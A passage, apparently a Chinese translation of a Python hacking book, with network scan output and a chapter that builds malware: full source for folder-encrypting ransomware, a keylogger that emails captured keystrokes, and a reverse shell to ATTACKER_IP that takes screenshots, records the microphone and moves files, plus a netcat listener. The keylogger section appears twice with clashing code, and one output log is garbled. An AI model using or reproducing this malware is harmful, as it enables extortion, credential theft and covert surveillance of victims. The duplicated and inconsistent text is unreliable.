============================ 192.168.1.106 ============================
Hostname:  IPv4: 192.168.1.106 MAC: 04:A2:22:95:7A:C0
Vendor: {'04:A2:22:95:7A:C0': 'Arcadyan'}
============================ 192.168.1.109 ============================
Hostname:  IPv4: 192.168.1.109 MAC: None
Vendor: {}
--- --------------------------- Ports Open ------------------------------
  TCP Port: 135 Status: open Reason: syn-ack
  Service: msrpc Product: Microsoft Windows RPC Version: 
  Extra info:  CPE: cpe:/o:microsoft:windows
--- -----------------------------------------------
  TCP Port: 139 Status: open Reason: syn-ack
  Service: netbios-ssn Product: Microsoft Windows netbios-ssn Version: 
  Extra info:  CPE: cpe:/o:microsoft:windows
--- -----------------------------------------------
  TCP Port: 5432 Status: open Reason: syn-ack
  Service: postgresql Product: PostgreSQL DB Version: 9.6.0 or later
  Extra info:  CPE: cpe:/a:postgresql:postgresql
--- -----------------------------------------------
```

例如，我的家用路由器有很多信息可以提取，它使用 vsftpd 版本 2.0.8 或更高版本开放了 FTP 端口。它还在端口 1900 上使用 Dropbear sshd 版本 2012.55 或 Portable SDK for UPnP devices 版本 1.6.19，以及其他各种端口。

对于连接的设备，总共检测到 3 台机器，我们能够获取大多数设备的 IP 和 MAC 地址，我们甚至发现 `192.168.1.109` 在端口 5432 上有一个 PostgreSQL 服务器在监听。

好了！从这里开始有很多事情要做。其中之一是尝试 Nmap 端口扫描器的异步版本。我鼓励您查看 `python-nmap` 的官方文档以获取详细信息。

## 章节总结

在本章中，我们做了出色的工作，制作了您可以在信息收集阶段使用的有价值工具。我们首先使用 WHOIS 数据库和 DNS 枚举提取有关域名的信息，然后构建了一个简单的子域名扫描器。接下来，我们创建了一个可用于提取有关 IP 地址地理位置信息的工具。最后，我们制作了三个用于端口扫描的脚本；第一个是简单的端口扫描器，第二个是线程化的端口扫描器，第三个是基于 Nmap 的端口扫描器，它不仅扫描端口，还扫描有关这些端口上运行的服务的各种信息。

# 第二章：构建恶意软件

恶意软件是一种旨在攻击计算机系统的计算机程序。恶意软件通常用于从用户计算机中窃取数据或损坏计算机系统。在本章中，我们将学习如何使用 Python 构建恶意软件。以下是我们将要制作的程序：

我们将制作一个可以加密系统中任何文件或文件夹的程序。加密密钥源自密码；因此，我们只能在支付赎金时提供密码。

我们将制作一个可以记录用户按下的所有键并通过电子邮件发送或报告到我们可以稍后检索的文件中的程序。

反向 Shell：我们将构建一个执行 shell 命令并将结果发送回远程机器的程序。之后，我们将为反向 shell 添加更多功能，例如截屏、录制麦克风、提取硬件和系统信息以及下载和上传任何文件。

## 制作勒索软件

### 引言

勒索软件是一种恶意软件，它加密系统的文件，只有在向攻击者支付一定金额后才会解密。

加密是编码信息的过程，只有授权方才能访问它。

加密有两种主要类型：对称加密和非对称加密。在对称加密（我们将使用）中，用于加密数据的密钥也可用于解密。相反，在非对称加密中，有两个密钥，一个用于加密（公钥），另一个用于解密（私钥）。因此，要构建勒索软件，加密是主要过程。

勒索软件有很多类型。我们将构建的勒索软件使用相同的密码来加密和解密数据。换句话说，我们使用密钥派生函数从密码派生密钥。因此，假设受害者向我们付款，我们将简单地提供密码来解密他们的文件。

因此，我们不是随机生成密钥，而是使用密码来派生密钥，并且有用于此目的的算法。其中一种算法是 Scrypt，这是一种基于密码的密钥派生函数，由 Colin Percival 于 2009 年创建。

### 入门

要开始编写勒索软件，我们将使用 `cryptography` 库：

```
$ pip install cryptography
```

有很多加密算法。我们将使用的库是基于 AES 算法构建的。

打开一个新文件，将其命名为 `ransomware.py` 并导入以下内容：

```python
import pathlib, os, secrets, base64, getpass
import cryptography
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives.kdf.scrypt import Scrypt
```

现在不用担心这些导入的库。我将在我们进行时解释代码的每个部分。

### 从密码派生密钥

首先，密钥派生函数需要在密码被哈希之前添加随机位；这些位通常称为盐，有助于增强安全性并防止字典和暴力攻击。让我们使用 `secrets` 模块制作一个生成该盐的函数：

```python
def generate_salt(size=16):
    """生成用于密钥派生的盐，`size` 是要生成的盐的长度"""
    return secrets.token_bytes(size)
```

我们使用 `secrets` 模块而不是 `random`，因为 `secrets` 用于生成适合密码生成、安全令牌、盐等的加密强随机数。

接下来，让我们制作一个从密码和盐派生密钥的函数：

```python
def derive_key(salt, password):
    """使用传递的 `salt` 从 `password` 派生密钥"""
    kdf = Scrypt(salt=salt, length=32, n=2**14, r=8, p=1)
    return kdf.derive(password.encode())
```

我们通过传递以下内容来初始化 `Scrypt` 算法：

`length`：所需的密钥长度（在这种情况下为 32）。

`n`：CPU/内存成本参数，必须大于 1 且是 2 的幂。

`r`：块大小参数。

`p`：并行化参数。

如文档中所述，`n`、`r` 和 `p` 可以调整 Scrypt 算法的计算和内存成本。RFC 7914 建议 `r=8`，`p=1`，而原始 Scrypt 论文建议 `n` 的最小值为 `2**14`（用于交互式登录）或 `2**20`（用于更敏感的文件）；您可以查看文档以获取更多信息。

接下来，我们制作一个加载先前生成的盐的函数：

```python
def load_salt():
    # 从 salt.salt 文件加载盐
    return open("salt.salt", "rb").read()
```

现在我们有了盐生成和密钥派生函数，让我们制作从密码生成密钥的核心函数：

```python
def generate_key(password, salt_size=16, load_existing_salt=False, save_salt=True):
    """从 `password` 和盐生成密钥。
    如果 `load_existing_salt` 为 True，它将从当前目录中名为 "salt.salt" 的文件加载盐。
    如果 `save_salt` 为 True，那么它将生成一个新盐并将其保存到 "salt.salt"
    """
    if load_existing_salt:
        # 加载现有盐
        salt = load_salt()
    elif save_salt:
        # 生成新盐并保存它
        salt = generate_salt(salt_size)
        with open("salt.salt", "wb") as salt_file:
            salt_file.write(salt)
    # 从盐和密码生成密钥
    derived_key = derive_key(salt, password)
    # 使用 Base 64 编码并返回它
    return base64.urlsafe_b64encode(derived_key)
```

上述函数接受以下参数：

`password`：用于生成密钥的密码字符串。

`salt_size`：一个整数，指示要生成的盐的大小。

`load_existing_salt`：一个布尔值，指示我们是否加载先前生成的盐。

`save_salt`：一个布尔值，指示我们是否保存生成的盐。

在我们加载或生成新盐之后，我们使用我们的 `derive_key()` 函数从密码派生密钥，并将密钥作为 Base64 编码的文本返回。

### 文件加密

现在，我们深入最令人兴奋的部分，加密和解密函数：

```python
def encrypt(filename, key):
    """给定一个文件名 (str) 和密钥 (bytes)，它加密文件并写入"""
    f = Fernet(key)
    with open(filename, "rb") as file:
        # 读取所有文件数据
        file_data = file.read()
    # 加密数据
    encrypted_data = f.encrypt(file_data)
    # 写入加密文件
    with open(filename, "wb") as file:
        file.write(encrypted_data)
```

非常简单，在我们从传递给此函数的密钥创建 `Fernet` 对象之后，我们读取文件数据并使用 `Fernet.encrypt()` 方法对其进行加密。

之后，我们获取加密数据并通过简单地使用相同的原始名称写入文件来覆盖原始文件。

### 文件解密

好的，完成了。现在进入解密函数，过程相同，只是我们将使用 `Fernet` 对象上的 `decrypt()` 函数而不是 `encrypt()`：

```python
def decrypt(filename, key):
    """给定一个文件名 (str) 和密钥 (bytes)，它解密文件并写入"""
    f = Fernet(key)
    with open(filename, "rb") as file:
        # 读取加密数据
        encrypted_data = file.read()
    # 解密数据
    try:
        decrypted_data = f.decrypt(encrypted_data)
    except cryptography.fernet.InvalidToken:
        print("[!] Invalid token, most likely the password is incorrect")
        return
    # 写入原始文件
    with open(filename, "wb") as file:
        file.write(decrypted_data)
```

我们添加了一个简单的 `try-except` 块来处理密码不正确时的异常。

### 加密和解密文件夹

太棒了！在测试我们的函数之前，我们需要记住勒索软件加密整个文件夹甚至整个计算机系统，而不仅仅是一个文件。因此，我们需要编写代码来加密文件夹及其子文件夹和文件。

让我们从加密文件夹开始：

```python
def encrypt_folder(foldername, key):
    # 如果是文件夹，则加密整个文件夹（即所有包含的文件）
    for child in pathlib.Path(foldername).glob("*"):
        if child.is_file():
            print(f"[*] Encrypting {child}")
            encrypt(child, key)
        elif child.is_dir():
            encrypt_folder(child, key)
```

并不那么复杂；我们使用 `pathlib` 模块的 `Path()` 类中的 `glob()` 方法来获取该文件夹中的所有子文件夹和文件。它与 `os.scandir()` 相同，只是 `pathlib` 返回 `Path` 对象而不是常规 Python 字符串。

在 `for` 循环内部，我们检查此子路径对象是文件还是文件夹。如果是文件，我们使用我们之前定义的 `encrypt()` 函数。如果是文件夹，我们递归运行 `encrypt_folder()`，但将子路径传递给 `foldername` 参数。

解密文件夹也是一样：

```python
def decrypt_folder(foldername, key):
    # 如果是文件夹，则解密整个文件夹
    for child in pathlib.Path(foldername).glob("*"):
        if child.is_file():
            print(f"[*] Decrypting {child}")
            decrypt(child, key)
        elif child.is_dir():
            decrypt_folder(child, key)
```

太好了！现在，我们要做的就是使用 `argparse` 模块使我们的脚本尽可能易于从命令行使用：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="File Encryptor Script with a Password")
    parser.add_argument("path", help="Path to encrypt/decrypt, can be a file or an entire folder")
    parser.add_argument("-s", "--salt-size", help="If this is set, a new salt with the passed size is generated",
                        type=int)
    parser.add_argument("-e", "--encrypt", action="store_true",
                        help="Whether to encrypt the file/folder, only -e or -d can be specified.")
    parser.add_argument("-d", "--decrypt", action="store_true",
                        help="Whether to decrypt the file/folder, only -e or -d can be specified.")
    args = parser.parse_args()

    if args.encrypt:
        password = getpass.getpass("Enter the password for encryption: ")
    elif args.decrypt:
        password = getpass.getpass("Enter the password you used for encryption: ")

    if args.salt_size:
        key = generate_key(password, salt_size=args.salt_size, save_salt=True)
    else:
        key = generate_key(password, load_existing_salt=True)

    encrypt_ = args.encrypt
    decrypt_ = args.decrypt

    if encrypt_ and decrypt_:
        raise TypeError("Please specify whether you want to encrypt the file or decrypt it.")
    elif encrypt_:
        if os.path.isfile(args.path):
            # 如果是文件，则加密它
            encrypt(args.path, key)
        elif os.path.isdir(args.path):
            encrypt_folder(args.path, key)
    elif decrypt_:
        if os.path.isfile(args.path):
            decrypt(args.path, key)
        elif os.path.isdir(args.path):
            decrypt_folder(args.path, key)
    else:
        raise TypeError("Please specify whether you want to encrypt the file or decrypt it.")
```

好的，我们期望总共四个参数，它们是要加密或解密的文件夹/文件的路径、盐大小（如果传递，则生成具有给定大小的新盐）以及是否通过 `-e` 或 `-d` 参数分别加密或解密。

## 运行代码

要测试我们的脚本，您必须想出不需要的文件或在计算机上的某个地方有它们的副本。在我的情况下，我在 `ransomware.py` 所在的同一目录中创建了一个名为 `test-folder` 的文件夹，并带来了一些 PDF 文档、图像、文本文件和其他文件。以下是其内容：

![](img/image-pg7novxi.jpg)

以下是 `Files` 文件夹中的内容：

![](img/image-91vmjwje.png)

其中 `Archive` 和 `Programs` 包含一些 zip 文件和可执行文件，让我们尝试加密整个 `test-folder` 文件夹：

```
$ python ransomware.py -e test-folder -s 32
```

我指定盐的大小为 32，并将 `test-folder` 传递给脚本。您将被提示输入加密密码；让我们使用 "1234"：

```
Enter the password for encryption:
[*] Encrypting test-folder\Documents\2171614.xlsx
[*] Encrypting test-folder\Documents\receipt.pdf
[*] Encrypting test-folder\Files\Archive\12_compressed.zip
[*] Encrypting test-folder\Files\Archive\81023_Win.zip
[*] Encrypting test-folder\Files\Programs\Postman-win64-9.15.2-Setup.exe
[*] Encrypting test-folder\Pictures\crai.png
[*] Encrypting test-folder\Pictures\photo-22-09.jpg
[*] Encrypting test-folder\Pictures\photo-22-14.jpg
[*] Encrypting test-folder\test.txt
[*] Encrypting test-folder\test2.txt
[*] Encrypting test-folder\test3.txt
```

您将被提示输入密码，`get_pass()` 会隐藏您输入的字符，因此更安全。

看起来脚本成功加密了整个文件夹！您可以在您想出的文件夹上自己测试它（我坚持，请不要在您需要且在其他地方没有副本的文件上使用它）。

文件保持相同的扩展名，但如果您右键单击，您将无法读取任何内容。

您还会注意到 `salt.salt` 文件出现在您当前的工作目录中。不要删除它，因为它是解密过程所必需的。

让我们尝试用错误的密码解密它，比如 "1235" 而不是 "1234"：

```
$ python ransomware.py -d test-folder
Enter the password you used for encryption:
[*] Decrypting test-folder\Documents\2171614.xlsx
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Documents\receipt.pdf
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Files\Archive\12_compressed.zip
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Files\Archive\81023_Win.zip
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Files\Programs\Postman-win64-9.15.2-Setup.exe
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Pictures\crai.png
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Pictures\photo-22-09.jpg
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\Pictures\photo-22-14.jpg
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\test.txt
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\test2.txt
[!] Invalid token, most likely the password is incorrect
[*] Decrypting test-folder\test3.txt
[!] Invalid token, most likely the password is incorrect
```

在解密过程中，不要传递 `-s`，因为它会生成一个新盐并覆盖用于加密的先前盐，因此您将无法恢复文件。您可以编辑代码以在解密时防止此参数。

文件夹仍然被加密，因为密码错误。让我们使用正确的密码 "1234" 重新运行：

```
$ python ransomware.py -d test-folder
Enter the password you used for encryption:
[*] Decrypting test-folder\Documents\2171614.xlsx
[*] Decrypting test-folder\Documents\receipt.pdf
[*] Decrypting test-folder\Files\Archive\12_compressed.zip
[*] Decrypting test-folder\Files\Archive\81023_Win.zip
[*] Decrypting test-folder\Files\Programs\Postman-win64-9.15.2-Setup.exe
[*] Decrypting test-folder\Pictures\crai.png
[*] Decrypting test-folder\Pictures\photo-22-09.jpg
[*] Decrypting test-folder\Pictures\photo-22-14.jpg
[*] Encrypting test-folder\test.txt
[*] Encrypting test-folder\test2.txt
[*] Encrypting test-folder\test3.txt
```

整个文件夹恢复到其原始形式；现在，所有文件都可读了！所以它正在工作！

## 制作键盘记录器

### 引言

键盘记录器是一种监视技术，用于监视和记录在特定计算机键盘上键入的每次击键。它也被认为是恶意软件，因为它可以不可见地在后台运行，用户无法注意到该程序的存在。

使用键盘记录器，您可以轻松地将其用于不道德的目的；您可以记录用户在键盘上键入的所有内容，包括凭据、私人消息等，并将它们发送回给您。

### 入门

我们将使用 `keyboard` 模块；让我们安装它：

```
$ pip install keyboard
```

此模块允许您完全控制键盘、挂钩全局事件、注册热键、模拟按键等等，尽管它是一个小模块。

我们将构建的 Python 脚本将执行以下操作：

在后台监听击键。

每当按下并释放一个键时，我们就将其添加到全局字符串变量中。

定期将此字符串变量的内容报告到本地文件（以上传到 FTP 服务器或使用 Google Drive API）或通过电子邮件。

让我们从导入必要的模块开始：

```python
import keyboard  # 用于键盘记录
import smtplib  # 使用 SMTP 协议 (gmail) 发送电子邮件

# Timer 用于使方法在 `interval` 时间后运行
from threading import Timer
from datetime import datetime
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
```

如果您选择通过电子邮件报告键盘日志，您应该在 Outlook 或任何其他电子邮件提供商（Gmail 除外）上设置一个电子邮件帐户，并确保允许第三方应用程序通过电子邮件和密码登录。

如果您考虑向您的 Gmail 帐户报告，Google 不再支持使用像我们这样的第三方应用程序。因此，您应该考虑使用 Gmail API 将电子邮件发送到您的帐户。

让我们初始化一些变量：

```python
SEND_REPORT_EVERY = 60  # 以秒为单位，60 表示 1 分钟，依此类推
EMAIL_ADDRESS = "email@provider.tld"
EMAIL_PASSWORD = "password_here"
```

显然，如果您想通过电子邮件报告键盘日志，您应该输入正确的电子邮件地址和密码。

将 `SEND_REPORT_EVERY` 设置为 60 意味着我们每 60 秒（即一分钟）报告一次键盘日志。请根据需要随意编辑此内容。

表示键盘记录器的最佳方法是为其创建一个类，此类中的每个方法执行特定任务：

```python
class Keylogger:
    def __init__(self, interval, report_method="email"):
        # 我们将把 SEND_REPORT_EVERY 传递给 interval
        self.interval = interval
        self.report_method = report_method
        # 这是包含 `self.interval` 内所有击键日志的字符串变量
        self.log = ""
        # 记录开始和结束日期时间
        self.start_dt = datetime.now()
        self.end_dt = datetime.now()
```

我们将 `report_method` 默认设置为 "email"，这表示我们将键盘日志发送到我们的电子邮件，您稍后会看到我们如何传递 "file"，它将保存到本地文件。

`self.log` 将是包含键盘日志的变量。我们还初始化了两个变量，它们携带报告期的开始和结束日期时间；如果我们想通过文件报告，它们有助于制作漂亮的文件名。

### 制作回调函数

现在，我们需要利用 `keyboard` 的 `on_release()` 函数，该函数接受一个回调，该回调将在每个 `KEY_UP` 事件（每当您释放键盘上的键时）被调用；此回调接受一个参数，即一个具有 `name` 属性的 `KeyboardEvent`，让我们实现它：

```python
    def callback(self, event):
        """每当发生键盘事件时调用此回调（即在此示例中释放键时）"""
        name = event.name
        if len(name) > 1:
            # 不是字符，特殊键（例如 ctrl、alt 等）
            # 用 [] 大写
            if name == "space":
                # " " 代替 "space"
                name = " "
            elif name == "enter":
                # 每次按下 ENTER 时添加一个新行
                name = "[ENTER]\n"
            elif name == "decimal":
                name = "."
            else:
                # 用下划线替换空格
                name = name.replace(" ", "_")
                name = f"[{name.upper()}]"
        # 最后，将键名添加到我们的全局 `self.log` 变量中
        self.log += name
```

因此，每当释放一个键时，按下的按钮就会被附加到 `self.log` 字符串变量中。

许多人联系我，要求为 `keyboard` 库不支持的特定语言制作键盘记录器。我说您总是可以打印 `name` 变量并查看它在调试时的样子，然后您可以制作一个 Python 字典，将您在控制台中看到的内容映射到您想要的输出。

### 报告到文本文件

如果您选择将键盘日志报告到本地文件，以下方法负责此操作：

```python
    def update_filename(self):
        # 构建由开始和结束日期时间标识的文件名
        start_dt_str = str(self.start_dt)[:-7].replace(" ", "-").replace(":", "")
        end_dt_str = str(self.end_dt)[:-7].replace(" ", "-").replace(":", "")
        self.filename = f"keylog-{start_dt_str}_{end_dt_str}"

    def report_to_file(self):
        """此方法在当前目录中创建一个日志文件，其中包含 `self.log` 变量中的当前键盘日志"""
        # 以写模式打开文件（创建它）
        with open(f"{self.filename}.txt", "w") as f:
            # 将键盘日志写入文件
            print(self.log, file=f)
        print(f"[+] Saved {self.filename}.txt")
```

`update_filename()` 方法很简单；我们获取记录的日期时间并将其转换为可读的字符串。之后，我们根据这些日期构建一个文件名，我们将使用它来命名我们的日志文件。

`report_to_file()` 方法创建一个名为 `self.filename` 的新文件，并将键盘日志保存在那里。

### 通过电子邮件报告

对于第二种报告方法（通过电子邮件），我们需要实现一个方法，当给定一条消息（在这种情况下是键盘日志）时，将其作为电子邮件发送（有关如何执行此操作的更多信息，请访问此在线教程）：

```python
    def prepare_mail(self, message):
        """从文本构建 MIMEMultipart 的实用函数
        它创建一个 HTML 版本和一个文本版本
        作为电子邮件发送"""
        msg = MIMEMultipart("alternative")
        msg["From"] = EMAIL_ADDRESS
        msg["To"] = EMAIL_ADDRESS
        msg["Subject"] = "Keylogger logs"
        # 简单的段落，随意编辑以添加花哨的 HTML
        html = f"""
        <html>
        <body>
            <p>{message}</p>
        </body>
        </html>
        """
        part1 = MIMEText(message, "plain")
        part2 = MIMEText(html, "html")
        msg.attach(part1)
        msg.attach(part2)
        return msg

    def send_mail(self, message):
        """使用 SMTP 协议发送邮件"""
        msg = self.prepare_mail(message)
        with smtplib.SMTP_SSL("smtp.gmail.com", 465) as server:
            server.login(EMAIL_ADDRESS, EMAIL_PASSWORD)
            server.sendmail(EMAIL_ADDRESS, EMAIL_ADDRESS, msg.as_string())
```

`prepare_mail()` 方法接受一条消息并返回一个 `MIMEMultipart` 对象，该对象包含纯文本版本和 HTML 版本。`send_mail()` 方法使用 SMTP 协议通过 Gmail 发送电子邮件。

### 主函数

现在，让我们制作主函数，该函数将负责调度报告：

```python
    def report(self):
        """
        这个函数会在 `self.interval` 秒后被调用
        它会打印键盘日志并清空它
        """
        if self.log:
            # 如果有键盘日志
            if self.report_method == "email":
                self.send_mail(self.log)
            elif self.report_method == "file":
                self.report_to_file()
            # 打印日志
            print(f"{'='*10} {'='*10}")
            print(self.log)
            print(f"{'='*10} {'='*10}")
        # 重置日志
        self.log = ""
        self.end_dt = datetime.now()
        # 重新调度报告
        timer = Timer(interval=self.interval, function=self.report)
        # 将计时器设置为守护线程，以便在主程序退出时退出
        timer.daemon = True
        timer.start()

    def start(self):
        # 开始记录键盘日志
        self.start_dt = datetime.now()
        # 开始监听键盘事件
        keyboard.on_release(callback=self.callback)
        # 开始报告
        self.report()
        print(f"{datetime.now()} - Started")
        # 阻塞主线程，以便键盘记录器可以继续运行
        keyboard.wait()
```

`report()` 方法在 `self.interval` 秒后被调用。它打印键盘日志并清空它。然后它重新调度自身。`start()` 方法开始记录键盘日志，开始监听键盘事件，并开始报告。最后，它阻塞主线程，以便键盘记录器可以继续运行。

## 运行代码

现在，让我们制作主代码来运行键盘记录器：

```python
if __name__ == "__main__":
    # 初始化键盘记录器
    keylogger = Keylogger(interval=SEND_REPORT_EVERY, report_method="file")
    # 开始键盘记录器
    keylogger.start()
```

保存文件并运行它：

```
$ python keylogger.py
```

它将开始记录键盘日志。您可以尝试在任何文本编辑器中键入一些内容，然后等待一分钟。您将看到一个名为 `keylog-...` 的文件被创建，其中包含您的键盘日志。

如果您想通过电子邮件报告，请将 `report_method` 更改为 "email" 并填写您的电子邮件地址和密码。然后运行脚本，您将收到包含键盘日志的电子邮件。

## 制作反向 Shell

### 引言

反向 shell 是一种技术，攻击者使用该技术与他们想要控制的计算机建立连接。它通常用于渗透测试和恶意软件开发。

在反向 shell 中，目标计算机（受害者）连接到攻击者的计算机（攻击者）。这与正向 shell 相反，在正向 shell 中，攻击者连接到目标计算机。

反向 shell 通常用于绕过防火墙和网络地址转换（NAT），因为出站连接通常比入站连接更少受到限制。

### 入门

我们将使用 `socket` 模块来创建反向 shell。让我们从一个简单的版本开始，该版本执行 shell 命令并将结果发送回攻击者。

打开一个新文件，将其命名为 `reverse_shell.py`，并添加以下代码：

```python
import socket
import subprocess
import sys

# 攻击者的 IP 地址和端口
ATTACKER_IP = "127.0.0.1"
ATTACKER_PORT = 4444

def create_socket():
    """创建一个套接字并连接到攻击者"""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((ATTACKER_IP, ATTACKER_PORT))
    return s

def execute_command(s, command):
    """执行命令并返回输出"""
    try:
        output = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT)
    except subprocess.CalledProcessError as e:
        output = e.output
    return output

def main():
    s = create_socket()
    while True:
        # 接收命令
        command = s.recv(1024).decode("utf-8")
        if command.lower() == "exit":
            break
        # 执行命令
        output = execute_command(s, command)
        # 发送输出
        s.send(output)
    s.close()

if __name__ == "__main__":
    main()
```

这个简单的反向 shell 连接到攻击者，接收命令，执行它们，并将输出发送回攻击者。

### 增强反向 Shell

现在，让我们增强反向 shell 以添加更多功能，例如截屏、录制麦克风、提取硬件和系统信息以及下载和上传文件。

我们将使用 `Pillow` 库进行截屏，使用 `sounddevice` 和 `scipy` 库进行麦克风录制，使用 `platform` 和 `psutil` 库进行系统信息提取。

首先，安装必要的库：

```
$ pip install Pillow sounddevice scipy psutil
```

现在，让我们更新 `reverse_shell.py` 以包含这些功能：

```python
import socket
import subprocess
import sys
import os
import platform
import psutil
from PIL import ImageGrab
import sounddevice as sd
from scipy.io.wavfile import write

# 攻击者的 IP 地址和端口
ATTACKER_IP = "127.0.0.1"
ATTACKER_PORT = 4444

def create_socket():
    """创建一个套接字并连接到攻击者"""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((ATTACKER_IP, ATTACKER_PORT))
    return s

def execute_command(command):
    """执行命令并返回输出"""
    try:
        output = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT)
    except subprocess.CalledProcessError as e:
        output = e.output
    return output

def take_screenshot():
    """截取屏幕截图并保存"""
    screenshot = ImageGrab.grab()
    screenshot.save("screenshot.png")
    return "Screenshot saved as screenshot.png"

def record_microphone(duration=5):
    """录制麦克风音频"""
    fs = 44100  # 采样率
    recording = sd.rec(int(duration * fs), samplerate=fs, channels=2)
    sd.wait()  # 等待录制完成
    write("recording.wav", fs, recording)
    return "Recording saved as recording.wav"

def get_system_info():
    """获取系统信息"""
    info = {
        "OS": platform.system(),
        "OS Version": platform.version(),
        "Architecture": platform.architecture()[0],
        "Processor": platform.processor(),
        "RAM": f"{psutil.virtual_memory().total / (1024 ** 3):.2f} GB",
        "Disk Usage": f"{psutil.disk_usage('/').percent}%"
    }
    return str(info)

def download_file(filename):
    """从攻击者下载文件"""
    with open(filename, "wb") as f:
        while True:
            data = s.recv(1024)
            if not data:
                break
            f.write(data)
    return f"Downloaded {filename}"

def upload_file(filename):
    """上传文件到攻击者"""
    with open(filename, "rb") as f:
        while True:
            data = f.read(1024)
            if not data:
                break
            s.send(data)
    return f"Uploaded {filename}"

def main():
    s = create_socket()
    while True:
        # 接收命令
        command = s.recv(1024).decode("utf-8")
        if command.lower() == "exit":
            break
        elif command.lower() == "screenshot":
            output = take_screenshot()
        elif command.lower().startswith("record"):
            try:
                duration = int(command.split()[1])
            except (IndexError, ValueError):
                duration = 5
            output = record_microphone(duration)
        elif command.lower() == "sysinfo":
            output = get_system_info()
        elif command.lower().startswith("download"):
            try:
                filename = command.split()[1]
                output = download_file(filename)
            except IndexError:
                output = "Usage: download <filename>"
        elif command.lower().startswith("upload"):
            try:
                filename = command.split()[1]
                output = upload_file(filename)
            except IndexError:
                output = "Usage: upload <filename>"
        else:
            output = execute_command(command)
        # 发送输出
        s.send(output.encode("utf-8"))
    s.close()

if __name__ == "__main__":
    main()
```

这个增强的反向 shell 现在支持以下命令：

`screenshot`：截取屏幕截图并保存。

`record <duration>`：录制麦克风音频指定的秒数（默认为 5 秒）。

`sysinfo`：获取系统信息。

`download <filename>`：从攻击者下载文件。

`upload <filename>`：上传文件到攻击者。

其他任何命令都将作为 shell 命令执行。

## 运行代码

要运行反向 shell，您需要在攻击者的机器上设置一个监听器。您可以使用 `netcat` 工具：

```
$ nc -lvp 4444
```

然后，在目标机器上运行 `reverse_shell.py`。您将获得一个 shell，您可以在其中输入命令。

例如，要截取屏幕截图，只需输入 `screenshot`。要录制音频，输入 `record 10`（录制 10 秒）。要获取系统信息，输入 `sysinfo`。

## 章节总结

在本章中，我们学习了如何使用 Python 构建恶意软件。我们制作了一个勒索软件，它可以加密和解密文件和文件夹。我们制作了一个键盘记录器，它可以记录击键并通过电子邮件或文件报告它们。我们制作了一个反向 shell，它可以执行 shell 命令、截屏、录制麦克风、提取系统信息以及下载和上传文件。

请记住，这些工具仅用于教育目的和授权的渗透测试。未经授权使用这些工具是非法的，并可能导致严重的法律后果。




{ 消息 }




# 第 2 章：构建恶意软件

## 键盘记录器

### 发送电子邮件

`prepare_mail()` 方法接收普通 Python 字符串格式的消息，并构建一个 `MIMEMultipart` 对象，该对象帮助我们同时生成邮件的 HTML 版本和纯文本版本。

然后，我们在 `sendmail()` 方法中使用 `prepare_mail()` 来发送电子邮件。请注意，我们使用了 Office365 SMTP 服务器来登录我们的电子邮件账户。如果你使用其他服务商，请使用他们的 SMTP 服务器。查看这个包含最常见电子邮件服务商 SMTP 服务器的列表。

最后，我们终止 SMTP 连接并打印一条简单的消息。

### 报告键盘日志

接下来，我们创建一个方法，每隔一段时间报告一次键盘日志。换句话说，它每次都会调用 `sendmail()` 或 `report_to_file()`：

```python
def report(self):
    """This function gets called every `self.interval`
    It basically sends keylogs and resets `self.log` variable"""
    if self.log:
        # if there is something in log, report it
        self.end_dt = datetime.now()
        # update `self.filename`
        self.update_filename()
        if self.report_method == "email":
            self.sendmail(EMAIL_ADDRESS, EMAIL_PASSWORD, self.log)
        elif self.report_method == "file":
            self.report_to_file()
        # if you don't want to print in the console, comment below
        print(f"[{self.filename}] - {self.log}")
    self.start_dt = datetime.now()
    self.log = ""
    timer = Timer(interval=self.interval, function=self.report)
    # set the thread as daemon (dies when main thread die)
    timer.daemon = True
    # start the timer
    timer.start()
```

因此，我们检查 `self.log` 变量是否有内容（用户在该时间段内按下了某些键）。如果有，我们通过将其保存到本地文件或作为电子邮件发送来报告它。

然后，我们将 `self.interval`（我将其设置为 1 分钟或 60 秒，你可以根据需要调整）和函数 `self.report()` 传递给 `Timer()` 类，然后在将其设置为守护线程后调用 `start()` 方法。

这样，我们刚刚实现的方法会将按键发送到电子邮件或保存到本地文件（基于 `report_method`），并在单独的线程中每隔 `self.interval` 秒递归调用自身。

### 完成键盘记录器

让我们定义调用 `on_release()` 方法的方法：

```python
def start(self):
    # record the start datetime
    self.start_dt = datetime.now()
    # start the keylogger
    keyboard.on_release(callback=self.callback)
    # start reporting the keylogs
    self.report()
    # make a simple message
    print(f"{datetime.now()} - Started keylogger")
    # block the current thread, wait until CTRL+C is pressed
    keyboard.wait()
```

这个 `start()` 方法是我们将在类外部调用的方法，因为它是核心方法；我们使用 `keyboard.on_release()` 方法来传递我们之前定义的 `callback()` 方法。

之后，我们调用在单独线程上运行的 `self.report()` 方法，最后使用 `keyboard` 模块的 `wait()` 方法来阻塞当前线程，以便我们可以使用 CTRL+C 退出程序。

现在我们完成了 `Keylogger` 类。我们需要做的就是实例化它：

```python
if __name__ == "__main__":
    # if you want a keylogger to send to your email
    # keylogger = Keylogger(interval=SEND_REPORT_EVERY, report_method="email")
    # if you want a keylogger to record keylogs to a local file
    # (and then send it using your favorite method)
    keylogger = Keylogger(interval=SEND_REPORT_EVERY, report_method="file")
    keylogger.start()
```

如果你想通过电子邮件接收报告，你应该取消注释第一个实例化，其中 `report_method="email"`。否则，如果你想通过文件将键盘日志报告到当前目录，那么你应该使用第二个，将 `report_method` 设置为 `"file"`。

当你使用电子邮件报告执行脚本时，它会记录你的按键。每分钟后，它会将所有日志发送到电子邮件；试一试吧！

## 运行代码

我使用 `report_method` 设置为 `"file"` 来运行这个：

```bash
$ python keylogger.py
```

